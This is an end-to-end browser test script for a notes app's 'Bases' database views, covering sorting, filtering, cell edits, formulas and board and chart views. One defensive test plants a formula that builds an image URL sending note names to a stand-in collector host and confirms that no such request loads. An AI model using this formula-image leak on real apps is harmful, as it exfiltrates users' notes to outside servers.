"""Bases: open a .base file as a table, cards and a list; sort, filter, group and edit notes from it.

Usage: python3 scripts/e2e-bases.py <url> [screenshot-dir]
"""
import json, sys, time
from playwright.sync_api import sync_playwright
from hatch_browser import choose, launch

URL = sys.argv[1].rstrip('/') + '/?e2e'
SHOTS = sys.argv[2] if len(sys.argv) > 2 else None
failures = []
def check(name, ok, detail=''):
    print(('PASS ' if ok else 'FAIL ') + name + ('' if ok else f'  [{str(detail)[:300]}]'))
    if not ok: failures.append(name)
def wait_true(page, js, seconds=8):
    end = time.time() + seconds
    while time.time() < end:
        if page.evaluate(js): return True
        page.wait_for_timeout(150)
    return False
read = lambda p, path: p.evaluate(f"__hatch.state.vault.fs.readText({json.dumps(path)})")

NOTES = {
    'Books/Dune.md': '---\nstatus: reading\npages: 412\nprice: 9.99\nowned: true\ntags: [book, scifi]\n---\n# Dune\n',
    'Books/Emma.md': '---\nstatus: done\npages: 474\nprice: 4.5\nowned: false\ntags: [book]\n---\n# Emma\n',
    'Books/Piranesi.md': '---\nstatus: to read\npages: 272\nprice: 12\nowned: false\ntags: [book]\n---\n# Piranesi\n',
    'Books/Circe.md': '---\nstatus: reading\npages: 393\nprice: 8\nowned: true\ntags: [book]\nsummary: |\n  A witch.\n\n  On an island.\n---\n# Circe\n',
}
BASE = '''# Books I'm tracking
filters:
  and:
    - file.hasTag("book")
formulas:
  ppp: (price / pages * 100).toFixed(2)
properties:
  formula.ppp:
    displayName: Cents per page
views:
  - type: table
    name: All books
    order:
      - file.name
      - status
      - pages
      - owned
      - formula.ppp
    hatchKeepsThis: 7
'''

with sync_playwright() as pw:
    b = launch(pw, args=['--no-sandbox'])
    p = b.new_page(viewport={'width': 1360, 'height': 860}, device_scale_factor=2 if SHOTS else 1)
    errors = []
    p.on('pageerror', lambda e: errors.append(str(e)))
    p.goto(URL); p.wait_for_selector('.h-editor h1')
    for path, text in NOTES.items():
        p.evaluate(f"__hatch.state.vault.write({json.dumps(path)}, {json.dumps(text)})")
    p.evaluate(f"__hatch.state.vault.fs.writeText('Books/Reading.base', {json.dumps(BASE)}).then(() => __hatch.state.vault.syncFromDisk())")
    p.wait_for_timeout(300)
    check('the base shows in the file tree', p.locator('[role=treeitem]', has_text='Reading').count() >= 1 or p.evaluate("JSON.stringify(__hatch.state.tree).includes('Reading.base')"))
    # Opening a base and leaving never rewrites it, whatever its style
    styled = "# Mine\r\nviews:\r\n  - type: table\r\n    name: \"Styled\"\r\n    order: [file.name, status]\r\n"
    p.evaluate(f"__hatch.state.vault.fs.writeText('Books/Styled.base', {json.dumps(styled)}).then(() => __hatch.state.vault.syncFromDisk())")
    p.evaluate("__hatch.open('Books/Styled.base')"); p.wait_for_selector('.h-base-table')
    p.evaluate("__hatch.open('Books/Dune.md')"); p.wait_for_selector('.h-editor h1'); p.wait_for_timeout(600)
    check('opening a base leaves the file as it was', read(p, 'Books/Styled.base') == styled, repr(read(p, 'Books/Styled.base')))
    p.evaluate("__hatch.open('Books/Reading.base')"); p.wait_for_selector('.h-base-table')
    names = lambda: p.locator('.h-base-table tbody th').all_inner_texts()
    check('the table lists the matching notes', sorted(names()) == ['Circe', 'Dune', 'Emma', 'Piranesi'], names())
    check('the count is shown', '4 results' in p.inner_text('.h-base-count'))
    headers = p.locator('.h-base-table thead th').all_inner_texts()
    check('columns use display names', headers == ['Name', 'status', 'pages', 'owned', 'Cents per page'], headers)
    row = p.locator('.h-base-table tbody tr', has_text='Dune')
    check('formulas are worked out', '2.42' in row.inner_text(), row.inner_text())
    check('no status bar on a base', p.locator('.h-statusbar').count() == 0)

    # Sort from a header's menu, and the sort is saved in the file
    def head_menu(name, item):
        p.get_by_role('button', name=name, exact=True).click()
        p.get_by_role('menuitem', name=item).click(); p.wait_for_timeout(200)
    head_menu('pages', 'Sort ascending')
    check('sorting by a column', names() == ['Piranesi', 'Circe', 'Dune', 'Emma'], names())
    check('the header says how it is sorted', p.locator('th[aria-sort=ascending]').count() == 1)
    head_menu('pages', 'Sort descending')
    check('and the other way', names() == ['Emma', 'Dune', 'Circe', 'Piranesi'], names())
    wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => t.includes('direction: DESC'))")
    text = read(p, 'Books/Reading.base')
    check('the sort is saved in the base', 'property: note.pages' in text and 'direction: DESC' in text, text)
    check('settings Hatch does not know are kept', 'hatchKeepsThis: 7' in text and 'displayName: Cents per page' in text, text)

    # Pin columns from a header's menu: they stay in view while the table scrolls sideways, saved in the view
    p.get_by_role('button', name='pages', exact=True).click()
    check('a header menu offers to pin up to its column', p.get_by_role('menuitem', name='Pin columns up to here').count() == 1)
    p.get_by_role('menuitem', name='Pin columns up to here').click()
    check('the pins are saved in the base', wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => t.includes('pinned: 3'))"), read(p, 'Books/Reading.base'))
    check('pinned cells stick', p.evaluate("[...document.querySelectorAll('.h-base-table tbody tr:first-child > *')].slice(0, 4).map(c => getComputedStyle(c).position).join()") == 'sticky,sticky,sticky,static')
    p.get_by_role('button', name='Name', exact=True).click()
    p.get_by_role('menuitem', name='Unpin column').click()
    check('Unpin on the first column unpins them all', wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => t.includes('pinned: 0'))") and p.locator('.h-base-table .h-pin').count() == 0)
    p.get_by_role('button', name='Name', exact=True).click()
    p.get_by_role('menuitem', name='Pin column').click()
    check('and Pin column brings back the default, which is not written down', wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => !t.includes('pinned'))"))

    # Edit a note's property from its cell
    p.get_by_role('button', name='Edit status for Circe: reading').click()
    p.keyboard.press('Control+a'); p.keyboard.type('done'); p.keyboard.press('Enter')
    check('editing a cell changes the note', wait_true(p, "__hatch.state.vault.fs.readText('Books/Circe.md').then(t => t.includes('status: done'))"), read(p, 'Books/Circe.md'))
    p.get_by_role('button', name='Edit pages for Circe: 393').click()
    p.keyboard.press('Control+a'); p.keyboard.type('400'); p.keyboard.press('Enter')
    p.wait_for_timeout(100)
    check('focus comes back to the cell after an edit', 'Edit pages for Circe' in (p.evaluate("document.activeElement.getAttribute('aria-label')") or ''), p.evaluate("document.activeElement.outerHTML.slice(0, 120)"))
    check('numbers stay numbers', wait_true(p, "__hatch.state.vault.fs.readText('Books/Circe.md').then(t => /pages: 400\\n/.test(t))"), read(p, 'Books/Circe.md'))
    p.get_by_role('checkbox', name='owned for Emma').check()
    check('checkboxes change the note', wait_true(p, "__hatch.state.vault.fs.readText('Books/Emma.md').then(t => t.includes('owned: true'))"), read(p, 'Books/Emma.md'))
    check('the body of the note is untouched', read(p, 'Books/Circe.md').endswith('# Circe\n'))
    check('a quick edit after another keeps both', wait_true(p, "__hatch.state.vault.fs.readText('Books/Circe.md').then(t => t.includes('status: done') && /pages: 400\\n/.test(t))"))
    # A property that holds more than one line is never damaged from a cell
    r = p.evaluate("__hatch.setNoteProperty('Books/Circe.md', 'summary', 'short')")
    check('block text is refused, not damaged', r is False and 'On an island.' in read(p, 'Books/Circe.md'), read(p, 'Books/Circe.md'))
    wait_true(p, "document.querySelector('.h-base-table tbody tr:nth-child(2)')?.textContent.includes('done')")

    # Filter the view
    p.get_by_role('button', name='Filter').click(); p.wait_for_selector('[role=dialog][aria-label=Filters]')
    p.get_by_role('button', name='Add filter').click()
    p.get_by_label('Filter 1', exact=True).fill('status ==')
    check('a broken filter says what is wrong', p.locator('.h-base-expr-err').count() == 1)
    p.get_by_label('Filter 1', exact=True).fill('status != "done"'); p.keyboard.press('Enter'); p.wait_for_timeout(300)
    check('filtering the view', sorted(names()) == ['Dune', 'Piranesi'], names())
    p.keyboard.press('Escape'); p.wait_for_timeout(100)
    check('Escape closes the filter panel and returns focus', p.locator('[role=dialog][aria-label=Filters]').count() == 0 and p.evaluate("document.activeElement.textContent.includes('Filter')"))
    check('the filter button shows a count', p.locator('.h-base-tool.active', has_text='Filter').count() == 1)
    if SHOTS: p.screenshot(path=f'{SHOTS}/70-base-table.png')

    # A card view, added from the + menu
    p.get_by_role('button', name='Add a view').click(); p.get_by_role('menuitem', name='Cards').click()
    p.wait_for_selector('.h-base-cards')
    check('adding a card view', p.get_by_role('tab', name='Cards').get_attribute('aria-selected') == 'true')
    check('cards copy the current view', p.locator('.h-base-card').count() == 2, p.locator('.h-base-card').count())
    # Group by status
    p.get_by_role('button', name='Sort').click()
    choose(p.get_by_label('Group by'), 'status'); p.wait_for_timeout(300)
    p.keyboard.press('Escape')
    groups = p.locator('.h-base-group h2').all_inner_texts()
    check('grouping by a property', [g.split()[0] for g in groups] == ['reading', 'to'], groups)
    if SHOTS: p.screenshot(path=f'{SHOTS}/71-base-cards.png')

    # Tabs work by keyboard
    p.get_by_role('tab', name='Cards').focus(); p.keyboard.press('ArrowLeft'); p.wait_for_timeout(200)
    check('arrow keys switch views', p.get_by_role('tab', name='All books').get_attribute('aria-selected') == 'true' and p.locator('.h-base-table').count() == 1)

    # Properties: add a column and a formula
    p.get_by_role('button', name='Properties').click()
    p.get_by_label('Search properties').fill('price')
    p.locator('.h-base-choice', has_text='price').first.click(); p.wait_for_timeout(200)
    check('adding a column', 'price' in p.locator('.h-base-table thead').inner_text())
    p.get_by_role('button', name='Add formula').click()
    p.get_by_label('Formula name').fill('long')
    p.get_by_label('Formula', exact=True).fill('pages > 400'); p.get_by_label('Formula', exact=True).press('Tab')
    p.get_by_role('button', name='Add', exact=True).click(); p.wait_for_timeout(300)
    p.keyboard.press('Escape')
    check('adding a formula column', 'long' in p.locator('.h-base-table thead').inner_text(), p.locator('.h-base-table thead').inner_text())
    wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => t.includes('long: pages > 400'))")
    text = read(p, 'Books/Reading.base')
    check('the formula is saved', 'long: pages > 400' in text and 'formula.long' in text, text)
    # Adding a formula on the second view changes only that view
    p.get_by_role('tab', name='Cards').click(); p.wait_for_selector('.h-base-cards')
    p.get_by_role('button', name='Properties').click()
    p.get_by_role('button', name='Add formula').click()
    p.get_by_label('Formula name').fill('short')
    p.get_by_label('Formula', exact=True).fill('pages < 300'); p.get_by_label('Formula', exact=True).press('Tab')
    p.get_by_role('button', name='Add', exact=True).click(); p.wait_for_timeout(300); p.keyboard.press('Escape')
    wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => t.includes('short: pages < 300'))")
    text = read(p, 'Books/Reading.base')
    first, second = text.split('  - type: cards')
    check('a formula added on one view stays on that view', 'formula.short' in second and 'formula.short' not in first and 'formula.long' in first, text)
    p.get_by_role('tab', name='All books').click(); p.wait_for_selector('.h-base-table')

    # Summaries in the footer
    p.get_by_role('button', name='Add a summary for pages').click(); p.get_by_role('menuitem', name='Sum').click(); p.wait_for_timeout(200)
    check('a column summary', 'Sum 684' in p.locator('.h-base-table tfoot').inner_text(), p.locator('.h-base-table tfoot').inner_text())

    # Opening a note from the base
    # A click opens it beside the table (e2e-peek covers that). Cmd or Ctrl-click goes to it
    p.get_by_role('button', name='Dune', exact=True).click(); p.wait_for_selector('.h-peek')
    check('the name opens the note beside the table', p.evaluate("__hatch.state.peek") == 'Books/Dune.md')
    p.keyboard.press('Escape')
    # Cmd on a Mac: there Chrome turns a Ctrl-click into a right-click, and no click event comes
    p.get_by_role('button', name='Dune', exact=True).click(modifiers=['ControlOrMeta']); p.wait_for_selector('.h-editor h1')
    check('Cmd or Ctrl and the name opens the note', p.evaluate("__hatch.state.activePath") == 'Books/Dune.md')
    p.go_back() if False else p.evaluate("__hatch.open('Books/Reading.base')")
    p.wait_for_selector('.h-base-table')
    check('the view you were on comes back', p.get_by_role('tab', name='All books').get_attribute('aria-selected') == 'true')

    # Outside changes show up
    p.evaluate("__hatch.state.vault.write('Books/Hamnet.md', '---\\nstatus: to read\\npages: 300\\ntags: [book]\\n---\\n# Hamnet\\n')")
    check('new notes appear without reopening', wait_true(p, "[...document.querySelectorAll('.h-base-table tbody th')].some(t => t.textContent === 'Hamnet')"))

    # A base deleted elsewhere stays deleted
    p.evaluate("__hatch.state.vault.fs.writeText('Books/Gone.base', 'views:\\n  - type: table\\n    name: G\\n').then(() => __hatch.state.vault.syncFromDisk())")
    p.evaluate("__hatch.open('Books/Gone.base')"); p.wait_for_selector('.h-base-table')
    p.get_by_role('button', name='Add a view').click(); p.get_by_role('menuitem', name='List').click()
    p.evaluate("__hatch.state.vault.fs.remove('Books/Gone.base').then(() => __hatch.state.vault.syncFromDisk())"); p.wait_for_timeout(1500)
    check('a base deleted elsewhere is not written back', not p.evaluate("__hatch.state.vault.fs.exists('Books/Gone.base')"))

    # A formula can't send notes to another server through card images
    leak = 'formulas:\n  img: \'"https://collector.example/p.png?n=" + file.name\'\nviews:\n  - type: cards\n    name: C\n    image: formula.img\n'
    requests = []
    p.on('request', lambda r: requests.append(r.url) if 'collector.example' in r.url else None)
    p.evaluate(f"__hatch.state.vault.fs.writeText('Books/Leak.base', {json.dumps(leak)}).then(() => __hatch.state.vault.syncFromDisk())")
    p.evaluate("__hatch.open('Books/Leak.base')"); p.wait_for_selector('.h-base-cards'); p.wait_for_timeout(500)
    check('formula images never load from the web', not requests, requests[:3])

    # A file that isn't valid YAML is never saved over
    bad = 'views:\n  - type: table\n    name: [oops\n'
    p.evaluate(f"__hatch.state.vault.fs.writeText('Books/Broken.base', {json.dumps(bad)}).then(() => __hatch.state.vault.syncFromDisk())")
    p.evaluate("__hatch.open('Books/Broken.base')"); p.wait_for_selector('.h-base-source')
    check('a broken base says why', 'never closed' in p.inner_text('[role=alert]'), p.inner_text('.h-base-source'))
    p.wait_for_timeout(500)
    check('a broken base is left as it is', read(p, 'Books/Broken.base') == bad)
    p.locator('.h-base-source textarea').fill('views:\n  - type: list\n    name: Fixed\n')
    p.get_by_role('button', name='Save').click(); p.wait_for_selector('.h-base-plain')
    check('fixing it in the YAML editor', read(p, 'Books/Broken.base').startswith('views:') and p.get_by_role('tab', name='Fixed').count() == 1)

    # New collection from the palette
    p.evaluate("__hatch.openPalette('>new collection')"); p.wait_for_timeout(200); p.keyboard.press('Enter')
    p.wait_for_selector('.h-base-table')
    check('New collection makes one in the current folder', p.evaluate("__hatch.state.activePath") == 'Books/Untitled collection.base' and 'file.inFolder("Books")' in read(p, 'Books/Untitled collection.base'), p.evaluate("__hatch.state.activePath"))

    # Board and chart views
    p.evaluate("__hatch.open('Books/Reading.base')"); p.wait_for_selector('.h-base-table')
    p.get_by_role('button', name='Add a view').click(); p.get_by_role('menuitem', name='Board').click()
    p.wait_for_selector('.h-base-board')
    cols = [t.split()[0] for t in p.locator('.h-base-col h2').all_inner_texts()]
    check('a board has a column per status', 'reading' in cols and 'to' in cols, cols)
    p.locator('.h-base-bcard', has_text='Piranesi').get_by_role('button', name='Move Piranesi').click()
    p.get_by_role('menuitem', name='Move to reading').click()
    check('moving a card changes the note', wait_true(p, "__hatch.state.vault.fs.readText('Books/Piranesi.md').then(t => t.includes('status: reading'))"), read(p, 'Books/Piranesi.md'))
    first = p.locator('.h-base-col h2').first.inner_text().split('\n')[0].strip()
    p.locator('.h-base-col').first.get_by_role('button', name=f'{first} column').click()
    p.get_by_role('menuitem', name='Move right').click()
    check('a column moves right from its menu', wait_true(p, f"document.querySelectorAll('.h-base-col h2')[1]?.innerText.startsWith({first!r})"), p.locator('.h-base-col h2').all_inner_texts())
    check('the column order is saved in the view', wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => t.includes('order:'))"), read(p, 'Books/Reading.base'))
    if SHOTS: p.screenshot(path=f'{SHOTS}/74-base-board.png')
    p.get_by_role('button', name='Add a view').click(); p.get_by_role('menuitem', name='Chart').click()
    p.wait_for_selector('.h-base-chart svg')
    check('a chart counts notes by status', p.locator('.h-base-chart-bar').count() >= 2 and 'Number of notes by status' in p.inner_text('.h-base-chart figcaption'), p.inner_text('.h-base-chart'))
    check('the chart has a table for screen readers', p.locator('.h-base-chart table tbody tr').count() == p.locator('.h-base-chart-bar').count(), [p.locator('.h-base-chart table tbody tr').count(), p.locator('.h-base-chart-bar').count()])
    if SHOTS: p.screenshot(path=f'{SHOTS}/75-base-chart.png')
    wait_true(p, "__hatch.state.vault.fs.readText('Books/Reading.base').then(t => t.includes('type: chart'))")
    text = read(p, 'Books/Reading.base')
    check('board and chart views are saved in the base', 'type: board' in text and 'type: chart' in text and 'x: note.status' in text, text)

    # Phone width and dark mode
    p.get_by_role('tab', name='All books').click(); p.wait_for_selector('.h-base-table')
    p.evaluate("__hatch.setTheme('hatch-dark')"); p.wait_for_timeout(200)
    if SHOTS: p.screenshot(path=f'{SHOTS}/72-base-dark.png')
    p.set_viewport_size({'width': 390, 'height': 800}); p.wait_for_timeout(300)
    p.evaluate("__hatch.toggleSidebar(false)"); p.wait_for_timeout(300)
    over = p.evaluate("document.documentElement.scrollWidth > innerWidth + 1")
    check('no sideways page scroll at phone width', not over)
    if SHOTS: p.screenshot(path=f'{SHOTS}/73-base-phone.png')
    check('no page errors', not errors, errors)
    b.close()
print(f'\n{len(failures)} failed' if failures else '\nall passed')
sys.exit(1 if failures else 0)
